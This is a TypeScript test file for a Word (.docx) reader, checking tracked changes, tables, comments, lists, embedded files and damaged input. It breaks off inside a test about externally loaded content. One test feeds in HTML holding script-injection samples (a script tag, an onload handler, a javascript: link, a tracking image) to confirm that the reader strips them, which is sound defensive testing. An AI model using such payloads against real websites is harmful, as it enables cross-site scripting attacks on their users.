import assert from 'node:assert/strict';
import { test } from 'node:test';
import { strFromU8, strToU8, unzipSync, zipSync } from 'fflate';
import { outlineOf } from '../../src/core/outline.ts';
import {
	DocxError,
	readDocx,
	readDocxWithSource,
} from '../../src/core/read.ts';
import type { DocxDocument, Paragraph, Table } from '../../src/core/types.ts';
import {
	BY,
	buildDocx,
	field,
	fieldChar,
	mark,
	paragraph,
	revision,
	run,
} from './build.ts';

const read = ( body: string, more = {} ) =>
	readDocx( buildDocx( { body, ...more } ) );
const first = ( doc: DocxDocument ) => doc.blocks[ 0 ] as Paragraph;
const texts = ( doc: DocxDocument, decision: 'accept' | 'reject' ) =>
	outlineOf( doc, decision ).nodes.map( ( node ) =>
		node.type === 'table'
			? node.rows.map( ( row ) => row.map( ( cell ) => cell.text ) )
			: `${ node.kind } ${ node.text }`
	);
const codes = ( doc: DocxDocument ) => doc.losses.map( ( { code } ) => code );
const deleted = ( text: string ) =>
	`<w:r><w:delText xml:space="preserve">${ text }</w:delText></w:r>`;

const STYLES = `
	<w:style w:type="paragraph" w:default="1" w:styleId="Normal"><w:name w:val="Normal"/></w:style>
	<w:style w:type="paragraph" w:styleId="berschrift1"><w:name w:val="heading 1"/><w:rPr><w:b/></w:rPr></w:style>
	<w:style w:type="paragraph" w:styleId="Mine"><w:name w:val="Mine"/><w:basedOn w:val="berschrift1"/></w:style>
	<w:style w:type="paragraph" w:styleId="BoldPar"><w:name w:val="Bold par"/><w:rPr><w:b/></w:rPr></w:style>
	<w:style w:type="character" w:styleId="Strong"><w:name w:val="Strong"/><w:rPr><w:b/></w:rPr></w:style>`;

test( 'revisions nest in every order and adjacent ones share a change', () => {
	const doc = read(
		paragraph(
			revision( 'ins', run( 'a' ) ) +
				revision(
					'ins',
					run( 'b' ) + revision( 'del', deleted( 'c' ) )
				) +
				revision( 'del', deleted( 'd' ) ) +
				revision( 'ins', run( 'e' ), 'w:author="Ben"' ),
			mark( 'ins' )
		)
	);
	const kinds = first( doc ).inlines.map( ( { changes } ) =>
		changes.map( ( id ) => doc.changes[ id ].kind )
	);
	assert.deepEqual( kinds, [
		[ 'insert' ],
		[ 'insert', 'delete' ],
		[ 'delete' ],
		[ 'insert' ],
	] );
	const [ ab, c, d, e ] = first( doc ).inlines;
	assert.equal( ab.type === 'text' && ab.text, 'ab' );
	assert.equal( ab.changes[ 0 ], c.changes[ 0 ] );
	assert.equal( c.changes[ 1 ], d.changes[ 0 ] );
	assert.equal( doc.changes[ e.changes[ 0 ] ].author, 'Ben' );
	assert.equal( doc.changes[ ab.changes[ 0 ] ].wordIds.length, 2 );
} );

test( 'headings, inherited and toggle properties', () => {
	const style = ( id: string ) => `<w:pStyle w:val="${ id }"/>`;
	const strong = '<w:rStyle w:val="Strong"/>';
	const doc = read(
		paragraph( run( 'x' ), style( 'berschrift1' ) ) +
			paragraph( run( 'x' ), style( 'Mine' ) ) +
			paragraph( run( 'x' ), style( 'BoldPar' ) ) +
			paragraph( run( 'x', strong ), style( 'BoldPar' ) ) +
			paragraph( run( 'x', strong ) ),
		{ parts: { styles: STYLES } }
	);
	const blocks = doc.blocks as Paragraph[];
	assert.deepEqual(
		blocks.map( ( block ) => block.format.heading ),
		[ 1, undefined, undefined, undefined, undefined ]
	);
	assert.deepEqual(
		blocks.map( ( block ) => !! block.inlines[ 0 ].format.bold ),
		[ false, true, true, false, true ]
	);
} );

test( 'a joined paragraph takes the style of the surviving mark', () => {
	const doc = read(
		paragraph( run( 'one ' ), mark( 'del' ) ) +
			paragraph( run( 'two' ), '<w:pStyle w:val="berschrift1"/>' ),
		{ parts: { styles: STYLES } }
	);
	assert.deepEqual( texts( doc, 'accept' ), [ 'h1 one two' ] );
	assert.deepEqual( texts( doc, 'reject' ), [ 'p one ', 'h1 two' ] );
} );

test( 'moves keep one of the two places', () => {
	const range = ( name: string, id: number ) =>
		`<w:${ name }RangeStart w:id="${ id }" w:name="m1" ${ BY }/>`;
	const doc = read(
		paragraph(
			range( 'moveFrom', 1 ) + revision( 'moveFrom', run( 'moved' ) ),
			mark( 'moveFrom' )
		) +
			'<w:moveFromRangeEnd w:id="1"/>' +
			paragraph( run( 'mid' ) ) +
			paragraph(
				range( 'moveTo', 2 ) + revision( 'moveTo', run( 'moved' ) ),
				mark( 'moveTo' )
			) +
			paragraph( '' )
	);
	assert.deepEqual( texts( doc, 'accept' ), [ 'p mid', 'p moved', 'p ' ] );
	assert.deepEqual( texts( doc, 'reject' ), [ 'p moved', 'p mid', 'p ' ] );
	assert.deepEqual(
		Object.values( doc.changes ).map( ( { moveName } ) => moveName ),
		[ 'm1', 'm1' ]
	);
} );

test( 'fields show their result, also across revisions', () => {
	const doc = read(
		paragraph(
			field( 'HYPERLINK "https://a.test/x" \\l "y"', run( 'link' ) ) +
				field( 'PAGE', run( '7' ) ) +
				revision(
					'ins',
					fieldChar( 'begin' ) +
						'<w:r><w:instrText> PAGE </w:instrText></w:r>'
				) +
				fieldChar( 'separate' ) +
				run( '8' ) +
				revision( 'ins', fieldChar( 'end' ) ) +
				field( 'SET a 5', run( '5' ) ) +
				fieldChar( 'begin' ) +
				run( 'no end' )
		)
	);
	const [ link ] = first( doc ).inlines;
	assert.equal( link.format.href, 'https://a.test/x#y' );
	assert.deepEqual( texts( doc, 'accept' ), [ 'p link78no end' ] );
	assert.deepEqual( texts( doc, 'reject' ), [ 'p link7no end' ] );
} );

test( 'numbers continue, restart and are written out', () => {
	const item = ( numId: number, level = 0 ) =>
		paragraph(
			run( 'x' ),
			`<w:numPr><w:ilvl w:val="${ level }"/><w:numId w:val="${ numId }"/></w:numPr>`
		);
	const doc = read(
		item( 1 ) + item( 1, 1 ) + item( 1 ) + item( 2 ) + item( 0 ),
		{
			parts: {
				numbering: `<w:abstractNum w:abstractNumId="0"><w:lvl w:ilvl="0"><w:start w:val="1"/><w:numFmt w:val="upperRoman"/><w:lvlText w:val="%1)"/></w:lvl><w:lvl w:ilvl="1"><w:start w:val="1"/><w:numFmt w:val="lowerLetter"/><w:lvlText w:val="%1.%2"/></w:lvl></w:abstractNum>
				<w:num w:numId="1"><w:abstractNumId w:val="0"/></w:num>
				<w:num w:numId="2"><w:abstractNumId w:val="0"/><w:lvlOverride w:ilvl="0"><w:startOverride w:val="5"/></w:lvlOverride></w:num>`,
			},
		}
	);
	assert.deepEqual(
		( doc.blocks as Paragraph[] ).map(
			( { format } ) => format.list?.start
		),
		[ 1, 1, 2, 5, undefined ]
	);
	const loss = doc.losses.find( ( { code } ) => code === 'list-numbering' );
	assert.match( loss!.message, /“I\) x”, “I\.a x”, “II\) x”/ );
} );

test( 'tables: spans, removed rows and cells', () => {
	const cell = ( text: string, properties = '' ) =>
		`<w:tc><w:tcPr>${ properties }</w:tcPr>${ paragraph(
			run( text )
		) }</w:tc>`;
	const row = ( cells: string, properties = '' ) =>
		`<w:tr><w:trPr>${ properties }</w:trPr>${ cells }</w:tr>`;
	const doc = read(
		`<w:tbl>${ row(
			cell( 'a', '<w:vMerge w:val="restart"/>' ) + cell( 'b' ),
			`<w:tblHeader/><w:del w:id="1" ${ BY }/>`
		) }${ row( cell( '', '<w:vMerge/>' ) + cell( 'c' ) ) }${ row(
			cell( 'd', '<w:gridSpan w:val="2"/>' ),
			`<w:ins w:id="2" ${ BY }/>`
		) }${ row(
			cell( 'e' ) + cell( 'f', `<w:cellDel w:id="3" ${ BY }/>` )
		) }</w:tbl>`
	);
	const table = doc.blocks[ 0 ] as Table;
	assert.equal( table.rows[ 0 ].cells[ 0 ].rowSpan, 2 );
	assert.equal( table.rows[ 0 ].header, true );
	assert.deepEqual( texts( doc, 'accept' ), [
		[ [ '', 'c' ], [ 'd' ], [ 'e' ] ],
	] );
	assert.deepEqual( texts( doc, 'reject' ), [
		[ [ 'a', 'b' ], [ 'c' ], [ 'e', 'f' ] ],
	] );
} );

test( 'comments: range, point, reply and resolved', () => {
	const comment = ( id: number, paraId: string ) =>
		`<w:comment w:id="${ id }" ${ BY } w:initials="A"><w:p w14:paraId="${ paraId }">${ run(
			`c${ id }`
		) }</w:p></w:comment>`;
	const doc = read(
		paragraph(
			run( 'a' ) +
				'<w:commentRangeStart w:id="0"/>' +
				run( 'b' ) +
				'<w:commentRangeEnd w:id="0"/><w:r><w:commentReference w:id="0"/></w:r>'
		) + paragraph( '<w:r><w:commentReference w:id="1"/></w:r>' ),
		{
			parts: {
				comments:
					comment( 0, 'AA' ) +
					comment( 1, 'BB' ) +
					comment( 2, 'CC' ),
				commentsExtended:
					'<w15:commentEx w15:paraId="aa" w15:done="1"/><w15:commentEx w15:paraId="CC" w15:paraIdParent="AA" w15:done="0"/>',
			},
		}
	);
	assert.deepEqual(
		first( doc ).inlines.map( ( inline ) => inline.comments ),
		[ [], [ '0' ] ]
	);
	const [ zero, one, two ] = doc.comments;
	assert.deepEqual(
		[ zero.resolved, zero.startKey, zero.text ],
		[ true, 'body/0', 'c0' ]
	);
	assert.deepEqual( [ one.startKey, one.endKey ], [ 'body/1', 'body/1' ] );
	assert.equal( two.parentId, '0' );
} );

test( 'text in symbol fonts and capitals is what Word shows', () => {
	const doc = read(
		paragraph(
			'<w:r><w:sym w:font="Wingdings" w:char="F0FC"/></w:r>' +
				run( '\uf061', '<w:rFonts w:ascii="Symbol"/>' ) +
				run( ' Straße', '<w:caps/>' ) +
				run( 'secret', '<w:vanish/>' )
		)
	);
	assert.deepEqual( texts( doc, 'accept' ), [ 'p ✔α STRAßE' ] );
	assert.deepEqual( codes( doc ), [
		'symbol',
		'appearance',
		'capitals',
		'hidden-text',
	] );
} );

test( 'only one branch of alternate content is read', () => {
	const box = ( text: string ) =>
		`<w:txbxContent>${ paragraph( run( text ) ) }</w:txbxContent>`;
	const doc = read(
		paragraph(
			`<w:r><mc:AlternateContent><mc:Choice Requires="wps"><w:drawing><wps:txbx>${ box(
				'new'
			) }</wps:txbx></w:drawing></mc:Choice><mc:Fallback><w:pict>${ box(
				'old'
			) }</w:pict></mc:Fallback></mc:AlternateContent></w:r>`
		)
	);
	const labels = first( doc ).inlines.map(
		( inline ) => inline.type === 'opaque' && inline.label
	);
	assert.deepEqual( labels, [ 'new' ] );
} );

test( 'unknown elements are reported and their text is kept', () => {
	const doc = read(
		`<w:future>${ paragraph(
			`<w:novel>${ run( 'kept' ) }</w:novel>`
		) }</w:future>`
	);
	assert.deepEqual( texts( doc, 'accept' ), [ 'p kept' ] );
	const messages = doc.losses.map( ( { message } ) => message ).join();
	assert.match( messages, /w:future/ );
	assert.match( messages, /w:novel/ );
} );

test( 'a format change without visible effect says what and who', () => {
	const doc = read(
		paragraph(
			run(
				'x',
				`<w:sz w:val="30"/><w:rPrChange w:id="1" ${ BY }><w:rPr><w:sz w:val="20"/></w:rPr></w:rPrChange>`
			)
		)
	);
	const loss = doc.losses.find(
		( { code } ) => code === 'format-change-not-shown'
	);
	assert.match( loss!.message, /text size, by Ann/ );
} );

test( 'the index leads from keys and changes to the source', () => {
	const { doc, index } = readDocxWithSource(
		buildDocx( {
			body: paragraph( revision( 'ins', run( 'a' ) ), mark( 'ins' ) ),
		} )
	);
	const node = index.nodes.get( 'body/0' )!;
	const { source } = index.parts[ index.documentPart ];
	assert.ok( source.slice( node.start, node.end ).startsWith( '<w:p>' ) );
	const [ id ] = first( doc ).inlines[ 0 ].changes;
	assert.equal( index.changeNodes.get( id )!.length, 2 );
} );

test( 'damaged input gives a DocxError, never a crash', () => {
	const bytes = buildDocx( {
		body: paragraph( revision( 'ins', run( 'text' ) ) ).repeat( 5 ),
	} );
	for ( let i = 0; i < bytes.length; i++ ) {
		const broken = bytes.slice();
		broken[ i ] = 255 - broken[ i ];
		for ( const input of [ broken, bytes.slice( 0, i ) ] ) {
			try {
				readDocx( input );
			} catch ( error ) {
				assert.ok( error instanceof DocxError, String( error ) );
			}
		}
	}
} );

test( 'a changed table layout is undone on reject', () => {
	const cell = ( text: string, now: string, before: string ) =>
		`<w:tc><w:tcPr>${ now }${ revision(
			'tcPrChange',
			`<w:tcPr>${ before }</w:tcPr>`
		) }</w:tcPr>${ paragraph( run( text ) ) }</w:tc>`;
	const plain = ( text: string ) =>
		`<w:tc>${ paragraph( run( text ) ) }</w:tc>`;
	const { doc } = readDocxWithSource(
		buildDocx( {
			body: `<w:tbl><w:tr>${ cell(
				'a',
				'<w:gridSpan w:val="2"/>',
				''
			) }</w:tr><w:tr>${ cell( 'c', '', '' ) }${ plain(
				'd'
			) }</w:tr></w:tbl><w:p/><w:tbl><w:tr>${ cell(
				'e',
				'<w:vMerge w:val="restart"/>',
				''
			) }${ plain( 'f' ) }</w:tr><w:tr>${ cell(
				'g',
				'<w:vMerge/>',
				''
			) }${ plain( 'h' ) }</w:tr></w:tbl>`,
		} )
	);
	// The first table would get a ragged edge, so it keeps its layout.
	const [ ragged, , second ] = outlineOf( doc, 'reject' ).nodes as any[];
	assert.equal( ragged.rows[ 0 ][ 0 ].colSpan, 2 );
	assert.deepEqual(
		second.rows.map( ( row: any[] ) => row.map( ( { text } ) => text ) ),
		[
			[ 'e', 'f' ],
			[ 'g', 'h' ],
		]
	);
	const accepted = outlineOf( doc, 'accept' ).nodes[ 2 ] as any;
	assert.equal( accepted.rows[ 0 ][ 0 ].rowSpan, 2 );
	assert.equal( accepted.rows[ 1 ].length, 1 );
} );

const chunk = ( name: string, target: string ) =>
	`<Relationship Id="${ name }" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="${ target }"/>`;

function withFile( name: string, bytes: Uint8Array, type: string ) {
	const files = unzipSync(
		buildDocx( {
			body: `${ paragraph( run( 'before' ) ) }<w:altChunk r:id="c1"/>${ paragraph(
				revision( 'ins', run( 'after' ) )
			) }`,
			relationships: chunk( 'c1', name ),
		} )
	);
	files[ `word/${ name }` ] = bytes;
	files[ '[Content_Types].xml' ] = strToU8(
		strFromU8( files[ '[Content_Types].xml' ] ).replace(
			'</Types>',
			`<Override PartName="/word/${ name }" ContentType="${ type }"/></Types>`
		)
	);
	return readDocx( zipSync( files ) );
}
const lines = ( doc: DocxDocument ) =>
	outlineOf( doc, 'accept' ).nodes.map( ( node ) =>
		node.type === 'table'
			? node.rows
					.map( ( row ) =>
						row.map( ( { text } ) => text ).join( '|' )
					)
					.join( '/' )
			: `${ node.kind } ${ node.text }`
	);

test( 'embedded Word files are read with their changes, comments and notes', () => {
	const inner = buildDocx( {
		body: paragraph(
			`<w:commentRangeStart w:id="0"/>${ revision(
				'del',
				'<w:r><w:delText>old</w:delText></w:r>'
			) }${ run( 'inner' ) }<w:commentRangeEnd w:id="0"/><w:r><w:commentReference w:id="0"/></w:r><w:r><w:footnoteReference w:id="2"/></w:r>`
		),
		parts: {
			comments: `<w:comment w:id="0" ${ BY }>${ paragraph(
				run( 'hello' )
			) }</w:comment>`,
			footnotes: `<w:footnote w:id="2">${ paragraph(
				run( 'note' )
			) }</w:footnote>`,
		},
		relationships: [ 'comments', 'footnotes' ]
			.map(
				( name ) =>
					`<Relationship Id="${ name }" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${ name }" Target="${ name }.xml"/>`
			)
			.join( '' ),
	} );
	const doc = withFile( 'a.docx', inner, 'application/x' );
	assert.deepEqual( lines( doc ), [ 'p before', 'p inner', 'p after' ] );
	assert.deepEqual( outlineOf( doc, 'accept' ).footnotes, [ 'note' ] );
	assert.deepEqual(
		Object.values( doc.changes ).map( ( { kind } ) => kind ),
		[ 'delete', 'insert' ]
	);
	assert.equal( doc.comments[ 0 ].text, 'hello' );
	assert.ok( doc.comments[ 0 ].startKey?.startsWith( 'body/1/import' ) );
} );

test( 'embedded HTML gives text only, and other formats a clear loss', () => {
	const html = `<!doctype html><html><head><title>no</title><script>alert(1)</script></head><body onload="x()"><h2>Head &amp; more</h2>
<p>One <b>bold <a href="javascript:x()">bad</a></b> <a href="https://a.test/">good</a><img src="https://track.test/x.png" alt="cat"><p>Two<br>lines
<ul><li>a<ol><li>b</ol><li>c</ul><style>p{}</style><table><tr><td colspan=2>x<tr><td>y<td>z</table>end</body></html>`;
	const doc = withFile( 'a.htm', strToU8( html ), 'text/html' );
	assert.deepEqual( lines( doc ), [
		'p before',
		'h2 Head & more',
		'p One bold bad good',
		'p Two\nlines',
		'li a',
		'li b',
		'li c',
		'x/y|z',
		'p end',
		'p after',
	] );
	assert.ok(
		! JSON.stringify( doc.blocks ).match( /javascript|track\.test/ )
	);
	assert.deepEqual(
		lines( withFile( 'a.txt', strToU8( 'x\r\ny\n' ), 'text/plain' ) ),
		[ 'p before', 'p x', 'p y', 'p after' ]
	);
	const rtf = withFile( 'a.rtf', strToU8( '{\\rtf1 hi}' ), 'text/rtf' );
	const loss = rtf.losses.find( ( { severity } ) => severity === 'lost' );
	assert.match( loss!.message, /Text is missing.*Word, save it/ );
} );

test( 'changes in text boxes and headers are named', () => {
	const box = `<w:r><w:pict><w:txbxContent>${ paragraph(
		run( 'In a box' ) + revision( 'ins', run( ' now' ) )
	) }</w:txbxContent></w:pict></w:r>`;
	const doc = readDocx(
		buildDocx( {
			body: paragraph( box ),
			parts: { hdr: paragraph( revision( 'ins', run( 'top' ) ) ) },
			relationships:
				'<Relationship Id="h" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/header" Target="hdr.xml"/>',
		} )
	);
	const message = ( code: string ) =>
		doc.losses
			.filter( ( loss ) => loss.code === code )
			.map( ( loss ) => loss.message )
			.join();
	assert.match( message( 'text-box' ), /“In a box now”/ );
	assert.match(
		message( 'hidden-tracked-change' ),
		/text boxes\) By Ann \(1\).*page headers\) By Ann \(1\)/
	);
} );

test( 'incomplete and altered files are told apart from other files', () => {
	const bytes = buildDocx( { body: paragraph( run( 'text' ) ) } );
	const codeOf = ( data: Uint8Array ) => {
		try {
			return readDocx( data ).losses[ 0 ]?.code;
		} catch ( error ) {
			return ( error as DocxError ).code;
		}
	};
	assert.equal( codeOf( bytes.slice( 0, 300 ) ), 'damaged' );
	assert.equal( codeOf( strToU8( 'hello' ) ), 'not-a-docx' );
	const files = unzipSync( bytes );
	const stored = zipSync( files, { level: 0 } );
	const at = Buffer.from( stored ).indexOf( '>text<' ) + 1;
	stored[ at ] = 'n'.charCodeAt( 0 );
	assert.equal( codeOf( stored ), 'damaged-bytes' );
} );

test( 'tables that touch are one table on a common grid', () => {
	const table = ( widths: number[], cells: string[] ) =>
		`<w:tbl><w:tblGrid>${ widths
			.map( ( width ) => `<w:gridCol w:w="${ width }"/>` )
			.join( '' ) }</w:tblGrid><w:tr>${ cells
			.map( ( text ) => `<w:tc>${ paragraph( run( text ) ) }</w:tc>` )
			.join( '' ) }</w:tr></w:tbl>`;
	const doc = read(
		`${ table( [ 2000, 2000 ], [ 'a', 'b' ] ) }<w:bookmarkEnd w:id="1"/>${ table(
			[ 4000 ],
			[ 'c' ]
		) }${ paragraph( run( 'x' ) ) }${ table( [ 1000 ], [ 'd' ] ) }`
	);
	assert.deepEqual(
		doc.blocks.map( ( { type } ) => type ),
		[ 'table', 'paragraph', 'table' ]
	);
	const [ joined ] = doc.blocks as Table[];
	assert.deepEqual(
		joined.rows.map( ( { key, cells } ) => [
			key,
			cells.map( ( { colSpan } ) => colSpan ),
		] ),
		[
			[ 'body/0/r0', [ 1, 1 ] ],
			[ 'body/1/r0', [ 2 ] ],
		]
	);
	assert.equal( doc.blocks[ 1 ].key, 'body/2' );
} );

test( 'Webdings symbols are shown', () => {
	const doc = read(
		paragraph( '<w:r><w:sym w:font="Webdings" w:char="F021"/></w:r>' )
	);
	assert.deepEqual( texts( doc, 'accept' ), [ 'p \u{1F577}' ] );
} );

test( 'capitals follow the language of the run', () => {
	const caps = ( language: string ) =>
		run( 'iı', `<w:caps/><w:lang w:val="${ language }"/>` );
	const doc = read(
		paragraph( caps( 'tr-TR' ) + caps( 'az-Latn-AZ' ) + caps( 'en-US' ) )
	);
	assert.deepEqual( texts( doc, 'accept' ), [ 'p İIİIII' ] );
} );

test( 'replies survive older and unknown namespaces, or are reported', () => {
	const NAMESPACE = 'http://schemas.microsoft.com/office/word/2012/wordml';
	const threads = ( content: string, namespace = NAMESPACE ) => {
		const files = unzipSync(
			buildDocx( {
				body: paragraph(
					'<w:r><w:commentReference w:id="0"/></w:r><w:r><w:commentReference w:id="1"/></w:r>'
				),
				parts: {
					comments: [ 'AA', 'BB' ]
						.map(
							( id, at ) =>
								`<w:comment w:id="${ at }" ${ BY }><w:p w14:paraId="${ id }">${ run(
									id
								) }</w:p></w:comment>`
						)
						.join( '' ),
					commentsExtended: content,
				},
			} )
		);
		// Another name: the relationship says what the part is.
		const text = strFromU8( files[ 'word/commentsExtended.xml' ] );
		delete files[ 'word/commentsExtended.xml' ];
		files[ 'word/threads.xml' ] = strToU8(
			text.replace( NAMESPACE, namespace )
		);
		const rels = 'word/_rels/document.xml.rels';
		files[ rels ] = strToU8(
			strFromU8( files[ rels ] ).replace(
				'</Relationships>',
				'<Relationship Id="t" Type="http://schemas.microsoft.com/office/2011/relationships/commentsExtended" Target="threads.xml"/></Relationships>'
			)
		);
		const doc = readDocx( zipSync( files ) );
		return [
			doc.comments[ 1 ].parentId,
			doc.comments[ 0 ].resolved,
			codes( doc ).includes( 'comment-threads' ),
		];
	};
	const good =
		'<w15:commentEx w15:paraId="AA" w15:done="1"/><w15:commentEx w15:paraId="BB" w15:paraIdParent="AA" w15:done="0"/>';
	for ( const namespace of [
		NAMESPACE,
		'http://schemas.microsoft.com/office/word/2010/11/wordml',
		'http://example.com/unknown',
	] ) {
		assert.deepEqual( threads( good, namespace ), [ '0', true, false ] );
	}
	assert.deepEqual( threads( good.replace( /"AA"/, '"XX"' ) ), [
		'0',
		undefined,
		true,
	] );
	assert.deepEqual( threads( '<w15:commentEx' ), [
		undefined,
		undefined,
		true,
	] );
} );

test( 'a row without a mark goes with the moves that hold all of it', () => {
	const cell = ( content: string ) => `<w:tc>${ content }</w:tc>`;
	const row = ( ...cells: string[] ) => `<w:tr>${ cells.join( '' ) }</w:tr>`;
	const ranged = ( kind: string, content: string, id: number, name = 'm' ) =>
		`<w:${ kind }RangeStart w:id="${ id }" w:name="${ name }" ${ BY }/>${ content }<w:${ kind }RangeEnd w:id="${ id }"/>`;
	const moved = ( kind: string, text: string ) =>
		cell( paragraph( revision( kind, run( text ) ) ) );
	const table = ( ...rows: string[] ) =>
		`<w:tbl>${ rows.join( '' ) }</w:tbl>`;
	const outlines = ( body: string ) => {
		const doc = read( body );
		return [ texts( doc, 'accept' ), texts( doc, 'reject' ) ];
	};
	const kept = row( cell( paragraph( run( 'kept' ) ) ) );

	for ( const [ kind, gone ] of [
		[ 'moveFrom', 0 ],
		[ 'moveTo', 1 ],
	] as const ) {
		const both = ( without: unknown[], full: unknown[] ) =>
			gone ? [ full, without ] : [ without, full ];
		const whole = row( moved( kind, 'a' ) );
		assert.deepEqual(
			outlines( table( kept, ranged( kind, whole, 900 ) ) ),
			both( [ [ [ 'kept' ] ] ], [ [ [ 'kept' ], [ 'a' ] ] ] )
		);
		assert.deepEqual(
			outlines( ranged( kind, table( whole ), 900 ) ),
			both( [], [ [ [ 'a' ] ] ] )
		);
		// An empty cell goes along, text that stays does not.
		assert.deepEqual(
			outlines(
				table(
					kept,
					ranged(
						kind,
						row( moved( kind, 'a' ), cell( '<w:p/>' ) ),
						900
					)
				)
			),
			both( [ [ [ 'kept' ] ] ], [ [ [ 'kept' ], [ 'a', '' ] ] ] )
		);
		assert.deepEqual(
			outlines(
				table(
					ranged(
						kind,
						row(
							moved( kind, 'a' ),
							cell( paragraph( run( 'b' ) ) )
						),
						900
					)
				)
			),
			both( [ [ [ '', 'b' ] ] ], [ [ [ 'a', 'b' ] ] ] )
		);
		// A move without a name does not take the row along.
		assert.deepEqual(
			outlines( table( whole ) ),
			both( [ [ [ '' ] ] ], [ [ [ 'a' ] ] ] )
		);
	}
	// Text that is not shown stays in the file, so its row does, too.
	const hidden = read(
		table(
			ranged(
				'moveFrom',
				row(
					moved( 'moveFrom', 'a' ),
					cell( paragraph( run( 'b', '<w:vanish/>' ) ) )
				),
				900
			)
		)
	);
	assert.equal(
		( hidden.blocks[ 0 ] as Table ).rows[ 0 ].movedBy,
		undefined
	);
	// Deleted text leaves the row.
	assert.deepEqual(
		texts(
			read(
				table(
					row(
						cell( paragraph( revision( 'del', deleted( 'a' ) ) ) )
					)
				)
			),
			'accept'
		),
		[ [ [ '' ] ] ]
	);
	// Every move that holds part of the row is listed.
	const two = read(
		table(
			row(
				cell(
					paragraph(
						ranged(
							'moveFrom',
							revision( 'moveFrom', run( 'a' ) ),
							900,
							'm1'
						)
					)
				),
				cell(
					paragraph(
						ranged(
							'moveFrom',
							revision(
								'moveFrom',
								run( 'b' ),
								'w:author="Ben"'
							),
							901,
							'm2'
						)
					)
				)
			)
		)
	);
	assert.deepEqual(
		( two.blocks[ 0 ] as Table ).rows[ 0 ].movedBy?.map(
			( id ) => two.changes[ id ].moveName
		),
		[ 'm1', 'm2' ]
	);
	assert.ok( codes( two ).includes( 'moved-row' ) );
} );

test( 'a paragraph with a hidden mark runs on into the next one', () => {
	const styles = { styles: STYLES };
	const HIDDEN = '<w:rPr><w:vanish/></w:rPr>';
	const HEADING = '<w:pStyle w:val="berschrift1"/>';
	const outline = ( body: string ) => {
		const doc = read( body, { parts: styles } );
		assert.deepEqual( texts( doc, 'accept' ), texts( doc, 'reject' ) );
		return texts( doc, 'accept' );
	};
	assert.deepEqual(
		outline(
			paragraph( run( 'a ' ), HEADING + HIDDEN ) +
				paragraph( run( 'b ' ), HIDDEN ) +
				paragraph( run( 'c' ) )
		),
		[ 'p a b c' ]
	);
	assert.deepEqual(
		outline(
			paragraph( run( 'a ' ), HIDDEN ) + paragraph( run( 'b' ), HEADING )
		),
		[ 'h1 a b' ]
	);
	// Also when the mark itself is tracked.
	for ( const kind of [ 'ins', 'del' ] ) {
		assert.deepEqual(
			outline(
				paragraph(
					run( 'a ' ),
					mark( kind ).replace( '</w:rPr>', '<w:vanish/></w:rPr>' )
				) + paragraph( run( 'b' ) )
			),
			[ 'p a b' ]
		);
	}
	// Not into a table, out of a cell, or when it is not really hidden.
	assert.deepEqual(
		outline(
			paragraph( run( 'a' ), HIDDEN ) +
				`<w:tbl><w:tr><w:tc>${ paragraph(
					run( 'b' ),
					HIDDEN
				) }</w:tc><w:tc><w:p/></w:tc></w:tr></w:tbl>` +
				paragraph(
					run( 'c' ),
					'<w:rPr><w:vanish w:val="0"/></w:rPr>'
				) +
				paragraph( run( 'd' ), '<w:rPr><w:webHidden/></w:rPr>' ) +
				paragraph( run( 'e' ), HIDDEN )
		),
		[ 'p a', [ [ 'b', '' ] ], 'p c', 'p d', 'p e' ]
	);

	const { doc, index } = readDocxWithSource(
		buildDocx( {
			body:
				paragraph( run( 'x' ) ) +
				paragraph(
					'<w:commentRangeStart w:id="0"/>' +
						run( 'a ' ) +
						'<w:commentRangeEnd w:id="0"/>',
					HIDDEN
				) +
				'<w:bookmarkStart w:id="9" w:name="_x"/><w:bookmarkEnd w:id="9"/>' +
				paragraph( run( 'b' ) ),
			parts: {
				comments: `<w:comment w:id="0" ${ BY }>${ paragraph(
					run( 'Why?' )
				) }</w:comment>`,
			},
		} )
	);
	assert.equal( doc.blocks.length, 2 );
	const { key } = doc.blocks[ 1 ];
	assert.deepEqual( [ ...index.joined.keys() ], [ key ] );
	assert.equal( index.joined.get( key )!.length, 2 );
	assert.equal( index.joined.get( key )![ 1 ], index.nodes.get( key ) );
	assert.equal( doc.comments[ 0 ].startKey, key );
	assert.equal( doc.comments[ 0 ].endKey, key );
	assert.deepEqual(
		( doc.blocks[ 1 ] as Paragraph ).inlines.map(
			( { comments } ) => comments
		),
		[ [ '0' ], [] ]
	);
	assert.ok( codes( doc ).includes( 'hidden-paragraph-mark' ) );
} );

test( 'headings and joined paragraphs keep the list that numbers them', () => {
	const NUMBER = '<w:numPr><w:ilvl w:val="0"/><w:numId w:val="1"/></w:numPr>';
	const HIDDEN = '<w:rPr><w:vanish/></w:rPr>';
	const item = paragraph( run( 'a' ), NUMBER );
	const doc = read(
		item +
			paragraph(
				run( 'b' ),
				'<w:pStyle w:val="berschrift1"/>' + NUMBER
			) +
			paragraph( run( 'c' ), NUMBER + HIDDEN ) +
			paragraph(
				run( 'd' ) + '<w:r><w:footnoteReference w:id="2"/></w:r>'
			) +
			item,
		{
			parts: {
				styles: STYLES,
				numbering:
					'<w:abstractNum w:abstractNumId="1"><w:lvl w:ilvl="0"><w:start w:val="1"/><w:numFmt w:val="decimal"/><w:lvlText w:val="%1."/></w:lvl></w:abstractNum><w:num w:numId="1"><w:abstractNumId w:val="1"/></w:num>',
				footnotes: `<w:footnote w:id="2">${ item }</w:footnote>`,
			},
		}
	);
	const numbers = ( blocks: DocxDocument[ 'blocks' ] ) =>
		blocks.map( ( block ) => {
			const { list, hiddenList } = ( block as Paragraph ).format;
			return [ list?.start, hiddenList?.start ];
		} );
	assert.deepEqual( numbers( doc.blocks ), [
		[ 1, undefined ],
		[ undefined, 2 ],
		[ undefined, 3 ],
		[ 4, undefined ],
	] );
	// Notes count on their own.
	assert.deepEqual( numbers( doc.footnotes[ 0 ].blocks ), [
		[ 1, undefined ],
	] );
} );

test( 'names what Word loads from another address, and loads none of it', () => {
	const OFFICE =
		'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
	const link = ( kind: string, target: string, id = 'x' ) =>
		`<Relationship Id="${ id }" Type="${ OFFICE }/${ kind }" Target="${ target }" TargetMode="External"/>`;
	const notices = ( doc: DocxDocument ) =>
		doc.losses.filter( ( { code } ) => code === 'external-content' );
	const settings = ( target: string ) => {
		const files = unzipSync(
			buildDocx( {
				body: paragraph( run( 'a' ) ),
				parts: { settings: '' },
			} )
